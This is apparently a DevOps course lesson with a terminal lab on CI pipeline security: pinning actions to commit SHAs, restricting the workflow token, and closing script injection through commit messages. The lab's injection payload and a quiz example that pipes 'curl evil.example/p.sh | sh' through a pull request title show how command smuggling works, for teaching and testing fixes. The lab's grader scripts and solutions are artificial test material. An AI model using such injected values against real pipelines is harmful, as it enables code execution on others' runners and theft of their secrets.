---
kind: lesson
id_key: 100-days/day-52/lesson
course: 100-days-of-devops
section: day-52-pipeline-security
section_title: "Day 52: Pipeline security and pinned actions"
section_position: 62
title: "Day 52: Pin what you run, limit the token, never trust input"
position: 0
estimated_minutes: 55
source:
  - original
lab:
  lab_type: terminal
  environment: mindforge/lab-ci:1
  max_duration: 50
  max_resets: 3
  hint_penalty_pct: 10
  is_required: true
  setup_script: |
    #!/bin/bash
    set -euo pipefail
    D=/home/labuser/work/day-52
    mkdir -p "$D/.orig"
    ci-up >/dev/null
    if [ ! -e "$D/.seeded" ]; then
      ci-repo secure-pipe "$D/secure-pipe" >/dev/null
      cd "$D/secure-pipe"
      mkdir -p scripts .gitea/workflows
      cat > build.sh <<'EOF'
    #!/bin/bash
    echo "building..."
    echo "workspace files:"
    ls -1
    EOF
      chmod +x build.sh
      cat > scripts/check-token.sh <<'EOF'
    #!/bin/bash
    # Tries to create a release with the workflow token. A least-privilege token must be refused.
    # Needs T (token) and API (repository API address) in the environment.
    code=$(curl -s -o /dev/null -w '%{http_code}' -H "Authorization: token ${T:?T is not set}" -H 'Content-Type: application/json' \
      -X POST "${API:?API is not set}/releases" -d '{"tag_name":"probe-token","name":"probe"}')
    if [ "$code" = 403 ] || [ "$code" = 401 ]; then echo "write blocked ($code)"; else echo "WRITE ALLOWED ($code)"; exit 1; fi
    EOF
      chmod +x scripts/check-token.sh
      cat > .gitea/workflows/build.yml <<'EOF'
    name: build
    on: [push]
    jobs:
      build:
        runs-on: ubuntu-latest
        steps:
          - uses: actions/checkout@main
          - name: show commit
            run: |
              echo "commit message: ${{ github.event.head_commit.message }}"
          - name: build
            run: ./build.sh
    EOF
      printf '# secure-pipe\n' > README.md
      git add -A && git commit -qm "initial: a working but careless pipeline" && git push -q origin main
      git rev-parse HEAD > "$D/.orig/seed-sha"
      echo "Repository: secure-pipe/. The only workflow is .gitea/workflows/build.yml. Find the commit of an action tag with: git ls-remote http://127.0.0.1:3300/actions/checkout.git refs/tags/v4" > "$D/README.txt"
      touch "$D/.seeded"
    fi
  tasks:
  - id_key: pin
    title: Pin the action to a full commit SHA
    points: 20
    is_stateful: true
    description: |
      `build.yml` uses `actions/checkout@main`: a **moving** reference. Whoever controls that repository can change what your pipeline runs, silently.

      Pin it to the commit that the tag `v4` of the lab's `actions/checkout` points at: `uses: actions/checkout@<40 hex characters>`. Put `# v4` as a comment after it so humans can read it. Commit, push and wait for a green run.
    verification_script: |
      R=secure-pipe; D=/home/labuser/work/day-52
      ci-up >/dev/null 2>&1 || { echo "the lab CI is not running: run ci-up"; exit 1; }
      cd $D/$R
      bad=0
      for f in .gitea/workflows/*.yml; do
        while IFS= read -r u; do
          case "$u" in ./*) continue;; esac
          repo=${u%@*}; ref=${u#*@}
          [[ "$ref" =~ ^[0-9a-f]{40}$ ]] || { echo "$f: '$u' is not pinned to a full 40 character commit SHA"; bad=1; continue; }
          want=$(git ls-remote http://127.0.0.1:3300/$repo.git "refs/tags/v4" | cut -f1)
          [ "$ref" = "$want" ] || { echo "$f: '$u' is not the commit of tag v4 of $repo"; bad=1; }
        done < <(python3 -c '
      import sys, yaml
      d = yaml.safe_load(open(sys.argv[1]))
      for j in (d.get("jobs") or {}).values():
          if j.get("uses"): print(j["uses"])
          for s in j.get("steps") or []:
              if s.get("uses"): print(s["uses"])
      ' $f)
      done
      [ $bad = 0 ] || exit 1
      grep -qE 'uses:[[:space:]]*actions/checkout@[0-9a-f]{40}' .gitea/workflows/build.yml || { echo "build.yml must still check the code out with actions/checkout"; exit 1; }
      git fetch -q origin; [ "$(git rev-parse HEAD)" = "$(git rev-parse origin/main)" ] || { echo "push your commit to origin main"; exit 1; }
      J=$(ci-latest $R)
      echo "$J" | jq -e '[.runs[]|select(.path|test("build.yml"))]|length>=1 and all(.[]; .status=="completed" and .conclusion=="success")' >/dev/null || { echo "no green build.yml run for the latest commit: push and wait (ci-status secure-pipe)"; exit 1; }
    hint_context: |
      Hint 1: `git ls-remote http://127.0.0.1:3300/actions/checkout.git refs/tags/v4` prints the commit hash (40 hex characters) and the ref.
      Hint 2: write `uses: actions/checkout@<hash> # v4` (a YAML comment after the value).
      Hint 3: if the run fails, check that you copied all 40 characters and nothing else.
    explanation_context: |
      A tag or branch in `uses: owner/action@ref` can be moved to different code at any time; a full commit SHA cannot. Pinning means the action you reviewed is the action that runs, which is the defence against a compromised or re-tagged action (the pipeline then has your secrets and your code). The cost is that updates are explicit, so teams use a bot to propose bumps. Only a full SHA counts: abbreviated ones are not accepted by the platform and tags such as `v4` still move. The check resolves the tag in the lab's action repository and requires your SHA to be exactly that commit.
    solution_script: |
      R=secure-pipe; D=/home/labuser/work/day-52
      cd $D/$R
      git checkout -q main; git fetch -q origin; git reset -q --hard "$(cat $D/.orig/seed-sha)"
      SHA=$(git ls-remote http://127.0.0.1:3300/actions/checkout.git refs/tags/v4 | cut -f1)
      sed -i "s|actions/checkout@main|actions/checkout@$SHA # v4|" .gitea/workflows/build.yml
      git add -A; git commit -qm "ci: pin actions/checkout to a commit"; git push -q -f origin main
      ci-wait $R 60
  - id_key: permissions
    title: Give the workflow token the least privilege
    points: 25
    is_stateful: true
    description: |
      The token a workflow receives can do what the repository settings allow, often more than a build needs. Restrict it to **read** access and prove it:

      1. add `permissions: contents: read` at the top level of `build.yml`;
      2. add a step named `token-check` that runs `./scripts/check-token.sh` with `T: ${{ secrets.GITHUB_TOKEN }}` and `API: ${{ github.server_url }}/api/v1/repos/${{ github.repository }}` in its `env:`. The script tries to create a release and exits non-zero if that works.

      Push and wait: the run must be green and the log must show `write blocked`.
    verification_script: |
      R=secure-pipe; D=/home/labuser/work/day-52
      ci-up >/dev/null 2>&1 || { echo "the lab CI is not running: run ci-up"; exit 1; }
      cd $D/$R
      python3 - <<'PY' || exit 1
      import yaml, sys
      d = yaml.safe_load(open(".gitea/workflows/build.yml"))
      perm = d.get("permissions")
      if not isinstance(perm, dict) or perm.get("contents") != "read" or any(v == "write" for v in perm.values()): print("set permissions: contents: read at the top level and grant nothing with write"); sys.exit(1)
      steps = d["jobs"]["build"]["steps"]; s = [x for x in steps if x.get("name") == "token-check"]
      if not s or "check-token.sh" not in s[0].get("run", ""): print("add a step named token-check that runs ./scripts/check-token.sh"); sys.exit(1)
      e = s[0].get("env") or {}
      if "secrets.GITHUB_TOKEN" not in str(e.get("T", "")) or "github.repository" not in str(e.get("API", "")): print("token-check needs env T and API as described"); sys.exit(1)
      import re
      rn = re.sub(r"(^|\s)#.*", "", s[0].get("run", "")).strip()
      if "write blocked" in rn or not re.match(r"^(bash |sh )?\./?scripts/check-token\.sh$", rn): print("token-check must run only ./scripts/check-token.sh (the script prints the result, do not print it yourself)"); sys.exit(1)
      PY
      git fetch -q origin; [ "$(git rev-parse HEAD)" = "$(git rev-parse origin/main)" ] || { echo "push your commit to origin main"; exit 1; }
      J=$(ci-latest $R)
      echo "$J" | jq -e '[.runs[]|select(.path|test("build.yml"))]|length>=1 and all(.[]; .status=="completed" and .conclusion=="success")' >/dev/null || { echo "no green build.yml run for the latest commit: push and wait"; exit 1; }
      ci-logs $R build | grep -q "^write blocked (40[13])$" || { echo "the token-check step must print: write blocked (403)"; exit 1; }
    hint_context: |
      Hint 1: `permissions:` is a top-level key (next to `on:` and `jobs:`); its value is a map such as `contents: read`.
      Hint 2: the step is `- name: token-check` with `env:` holding `T` and `API` and `run: ./scripts/check-token.sh`.
      Hint 3: if the log says `WRITE ALLOWED`, the permissions block is missing or misplaced (a `write` entry also grants it).
    explanation_context: |
      Every run gets a token. Whatever it is allowed to do, a malicious or compromised step can do: create releases, push branches, edit issues. So give it the minimum (usually read-only `contents`) at the workflow level and raise it in the single job that needs more, as you did for publishing on day 51. A permission block you wrote but never tested is a belief, so the lab includes a probe that actually tries a forbidden write; this is a pattern worth copying into real pipelines. The check requires the block, the probe step and the log line that shows the refusal.
    solution_script: |
      R=secure-pipe; D=/home/labuser/work/day-52
      cd $D/$R
      git checkout -q main; git fetch -q origin; git reset -q --hard origin/main
      SHA=$(git ls-remote http://127.0.0.1:3300/actions/checkout.git refs/tags/v4 | cut -f1)
      cat > .gitea/workflows/build.yml <<EOF
      name: build
      on: [push]
      permissions:
        contents: read
      jobs:
        build:
          runs-on: ubuntu-latest
          steps:
            - uses: actions/checkout@$SHA # v4
            - name: show commit
              run: |
                echo "commit message: \${{ github.event.head_commit.message }}"
            - name: build
              run: ./build.sh
            - name: token-check
              env:
                T: \${{ secrets.GITHUB_TOKEN }}
                API: \${{ github.server_url }}/api/v1/repos/\${{ github.repository }}
              run: ./scripts/check-token.sh
      EOF
      git add -A; git commit -qm "ci: read-only token and a probe that proves it"; git push -q -f origin main
      ci-wait $R 60
  - id_key: injection
    title: Close a script injection hole
    points: 30
    is_stateful: true
    description: |
      The step `show commit` pastes `${{ github.event.head_commit.message }}` straight into a shell command. The expression is replaced **before** the shell sees the text, so anyone who can choose a commit message can run commands on the runner.

      Fix the workflow: pass the message to the step through an environment variable (`env:`) and print it with a quoted variable. Do not leave any `${{ github.event... }}` expression inside a `run:` script.

      Then prove it with a hostile commit: make a commit whose message is exactly
      `ok"; echo pwned > injected.txt; echo "`
      (use `git commit --allow-empty -m '...'`), push it, and wait. The log must show the message as plain text and no `injected.txt` file may appear in the workspace listing.
    verification_script: |
      R=secure-pipe; D=/home/labuser/work/day-52
      ci-up >/dev/null 2>&1 || { echo "the lab CI is not running: run ci-up"; exit 1; }
      cd $D/$R
      python3 - <<'PY' || exit 1
      import yaml, sys, re
      d = yaml.safe_load(open(".gitea/workflows/build.yml"))
      for s in d["jobs"]["build"]["steps"]:
          if re.search(r"\$\{\{\s*github\.event", s.get("run", "")): print("step '%s' still puts a github.event expression inside run:" % s.get("name")); sys.exit(1)
      st = [s for s in d["jobs"]["build"]["steps"] if s.get("name") == "show commit"]
      if not st or "head_commit.message" not in str((st[0].get("env") or {})): print("keep the step 'show commit' and give it an env variable that holds github.event.head_commit.message"); sys.exit(1)
      names = [k for k, v in (st[0].get("env") or {}).items() if "head_commit.message" in str(v)]
      if not any(re.search(r"\$\{?%s\b" % n, st[0].get("run", "")) for n in names): print("the step must print the message through its env variable (\"$NAME\")"); sys.exit(1)
      PY
      git fetch -q origin; [ "$(git rev-parse HEAD)" = "$(git rev-parse origin/main)" ] || { echo "push your commits to origin main"; exit 1; }
      MSG=$(git log -1 --format=%B | sed -e :a -e '/^\n*$/{$d;N;ba' -e '}')
      [ "$MSG" = 'ok"; echo pwned > injected.txt; echo "' ] || { echo "the latest commit message must be exactly: ok\"; echo pwned > injected.txt; echo \""; exit 1; }
      J=$(ci-latest $R)
      echo "$J" | jq -e '[.runs[]|select(.path|test("build.yml"))]|length>=1 and all(.[]; .status=="completed" and .conclusion=="success")' >/dev/null || { echo "no green build.yml run for the hostile commit: push and wait"; exit 1; }
      LOG=$(ci-logs $R build)
      echo "$LOG" | grep -qF 'commit message: ok"; echo pwned > injected.txt; echo "' || { echo "the log must show the hostile message as plain text: commit message: <message>"; exit 1; }
      echo "$LOG" | grep -q '^injected.txt$' && { echo "injected.txt exists in the workspace: the message was executed as a command"; exit 1; }
      exit 0
    hint_context: |
      Hint 1: `env:` on the step: `MSG: ${{ github.event.head_commit.message }}`, and in the `run: |` block `echo "commit message: $MSG"`. The value is passed as data, never parsed as shell code.
      Hint 2: keep the step name `show commit`. The expression moves to `env:`; `run:` contains only `$MSG`.
      Hint 3: create the hostile commit with `git commit --allow-empty -m 'ok"; echo pwned > injected.txt; echo "'` (single quotes around the message), then `git push origin main`.
    explanation_context: |
      `${{ ... }}` is text substitution done before the shell runs, so untrusted values (commit messages, branch names, issue and pull request titles, PR bodies) become part of the script. A value containing a quote and a semicolon ends your command and starts theirs. The fix is to move the expression into `env:`: the shell receives it as an ordinary variable, and quoted `"$MSG"` expands to data. This is the single most exploited workflow weakness; the same rule applies to inputs of `workflow_dispatch` and to anything from `github.event`. The check sends exactly such a message through your pipeline and looks for both the literal text and for the file that a successful attack would create.
    solution_script: |
      R=secure-pipe; D=/home/labuser/work/day-52
      cd $D/$R
      git checkout -q main; git fetch -q origin; git reset -q --hard origin/main
      SHA=$(git ls-remote http://127.0.0.1:3300/actions/checkout.git refs/tags/v4 | cut -f1)
      cat > .gitea/workflows/build.yml <<EOF
      name: build
      on: [push]
      permissions:
        contents: read
      jobs:
        build:
          runs-on: ubuntu-latest
          steps:
            - uses: actions/checkout@$SHA # v4
            - name: show commit
              env:
                MSG: \${{ github.event.head_commit.message }}
              run: |
                echo "commit message: \$MSG"
            - name: build
              run: ./build.sh
            - name: token-check
              env:
                T: \${{ secrets.GITHUB_TOKEN }}
                API: \${{ github.server_url }}/api/v1/repos/\${{ github.repository }}
              run: ./scripts/check-token.sh
      EOF
      git add -A; git commit -qm "ci: pass the commit message through env"
      git push -q -f origin main
      git commit -q --allow-empty -m 'ok"; echo pwned > injected.txt; echo "'
      git push -q origin main
      ci-wait $R 60
---

A pipeline is code that runs with your credentials on a machine that fetches other people's code. That makes it an attack target: if an attacker controls a step, they hold your tokens, your deploy rights and your build output. Today you close three common holes in `secure-pipe`: unpinned actions, an over-powered token, and untrusted text inside shell scripts.

## Pin what you run

`uses: owner/action@ref` downloads and executes someone else's code at every run. A branch (`main`) or tag (`v4`) is a name that its owner can point at different code at any time. Only a **full commit SHA** is immutable.

```yaml
- uses: actions/checkout@<40 hexadecimal characters> # v4
```

Keep the readable version as a comment, and update pins deliberately (a dependency bot can open the pull requests). Treat third-party actions like any dependency: prefer well-known ones, read what they do with your secrets, and fork critical ones. In this lab the actions live in the local `actions` organisation; `git ls-remote <url> refs/tags/v4` shows what a tag points at.

[[lab-task:1]]

## Least privilege for the job token

Each run receives a token (`secrets.GITHUB_TOKEN`) whose rights come from the repository settings and from the `permissions:` key. Default to read-only and grant write only where a job needs it:

```yaml
permissions:
  contents: read        # workflow level: nothing can write
jobs:
  publish:
    permissions:
      contents: write   # only this job
```

Do not trust that the block "does something": test it. A probe step that attempts a forbidden action and fails the build when it succeeds is cheap insurance. Also keep secrets away from pull requests from forks, which run code the maintainers did not review.

[[lab-task:2]]

## Never paste untrusted text into a script

Expressions are substituted into the script text first and executed afterwards. Values chosen by outsiders, such as commit messages, branch names and pull request titles, can therefore inject commands:

```yaml
# vulnerable: the message becomes part of the script
run: |
  echo "message: ${{ github.event.head_commit.message }}"

# safe: the message arrives as data in an environment variable
env:
  MSG: ${{ github.event.head_commit.message }}
run: |
  echo "message: $MSG"
```

Always quote variables in the shell, and prefer actions or scripts that take arguments over building command lines from text. Review rule of thumb: any `${{ }}` inside `run:` that is not a number, a fixed name or your own constant is a finding.

[[lab-task:3]]

```knowledge-check
{ "questions": [
  { "id": "d52-q1", "type": "mcq",
    "prompt": "Why is 'uses: some/action@v2' weaker than 'uses: some/action@<full commit SHA>'?",
    "options": [
      {"id": "a", "text": "The tag v2 can be moved to different code, the commit SHA cannot, so a pinned action is exactly what you reviewed"},
      {"id": "b", "text": "Tags are slower to download"},
      {"id": "c", "text": "Tags are not allowed in YAML"},
      {"id": "d", "text": "A SHA makes the action run faster"}
    ],
    "correct": "a",
    "explanation": "Tags and branches are mutable names. A compromised or careless maintainer can re-point them. A commit hash identifies content." },
  { "id": "d52-q2", "type": "mcq",
    "prompt": "A workflow runs: echo \"title: ${{ github.event.pull_request.title }}\". A contributor opens a pull request titled: x\"; curl evil.example/p.sh | sh; \". What happens?",
    "options": [
      {"id": "a", "text": "The title is substituted into the script, the quote ends the echo, and the injected command runs on the runner"},
      {"id": "b", "text": "Nothing: titles are always escaped"},
      {"id": "c", "text": "The platform rejects the pull request"},
      {"id": "d", "text": "The step is skipped"}
    ],
    "correct": "a",
    "explanation": "Substitution happens before the shell runs. Pass untrusted values through env: and quote them in the script." }
] }
```
